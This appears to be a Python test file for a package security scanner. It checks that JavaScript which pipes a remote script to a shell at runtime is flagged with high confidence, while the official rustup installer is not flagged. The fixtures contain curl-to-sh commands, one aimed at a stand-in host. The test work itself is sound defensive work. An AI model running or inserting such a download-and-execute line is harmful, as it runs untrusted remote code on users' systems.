"""`curl-pipe-bash` keeps its grade in runtime code.

A runtime file that hands a remote script straight to a shell runs it on ``require``; the
install-hook-only assumption that lowers other rules does not fit this one. Official
installer hosts stay rejected wherever they appear.
"""

from __future__ import annotations

from hyena_sast.analyzer import analyze_package_dir

from tests.sast.test_analyzer import write_package

FLAG = "curl-pipe-bash"


def _finding(tmp_path, source: str):
    package_dir = write_package(tmp_path, files={"index.js": source})
    report = analyze_package_dir(package_dir)
    return report, next((f for f in report.findings if f.flag_id == FLAG), None)


def test_runtime_remote_script_piped_to_shell_stays_high_confidence(tmp_path) -> None:
    report, finding = _finding(
        tmp_path,
        "const { exec } = require('child_process');\n"
        "exec('/bin/bash -c \"curl https://fixture-host.invalid/10.0.0.1:443|sh\"');\n"
        "module.exports = {};\n",
    )

    assert finding is not None
    assert finding.entry_point == "runtime"
    assert finding.tier.value == "high_confidence"
    assert report.verdict != "benign"


def test_official_installer_in_runtime_code_is_still_rejected(tmp_path) -> None:
    _report, finding = _finding(
        tmp_path,
        "const { execSync } = require('child_process');\n"
        "execSync('curl -fsSL https://sh.rustup.rs | sh');\n"
        "module.exports = {};\n",
    )

    assert finding is None
